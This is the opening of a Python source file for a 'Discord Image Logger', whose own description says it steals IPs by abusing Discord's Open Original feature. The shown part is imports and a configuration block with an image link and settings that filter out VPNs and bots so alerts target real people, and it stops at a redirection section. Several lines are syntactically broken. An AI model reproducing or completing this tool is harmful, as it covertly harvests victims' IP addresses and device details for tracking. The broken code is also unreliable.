# Discord Image Logger
# By aminox | https://github.com/aminoxzbi

from http.server import BaseHTTPRequestHandler
from urllib import parse
import traceback, requests, base64, httpagentparser

app_ = "Discord Image Logger"
description - "A simple application which allows you to steal IPs and more by abusing Discord's Open Original feature"
_version __= "v2.0"
author = "Dekrypt"

config = {
    # BASE CONFIG #

"image": "https://cdn.discordapp.com/attachments/1401634078230450329/1544807462010495046/Capture_decran_2026-08-30_222050.png?ex=6a99d990&is=6a988810&hm=5a6e29dda78fd73a11e8d8bcef09005b97b7f11457ef6a342845abcae4f73c5a&"
    "vpnCheck": 1, # Prevents VPNs from triggering the alert
            # = 0 = No Anti-VPN
            # = 1 . Don't ping when a VPN is suspected
            # 2 . Don't send an alert when a VPN is suspected

    "linkAlerts": True, # Alert when someone sends the link (May not work if the link is sent a bunch of times within a few minutes of each other)
    "buggedImage": True, # Shows a loading image as the preview when sent in Discord (May just appear as a random colored image on some devices)

    "antiBot": 1, # Prevents bots from triggering the alert
                 # 0 . No Anti-Bot
                 # 1 . Don't ping when it's possibly a bot
                 # 2 = Don't ping when it's 100% a bot
                 # 3 . Don't send an alert when it's possibly a bot
                 # 4 . Don't send an alert when it's 100% a bot

  
# REDIRECTION #
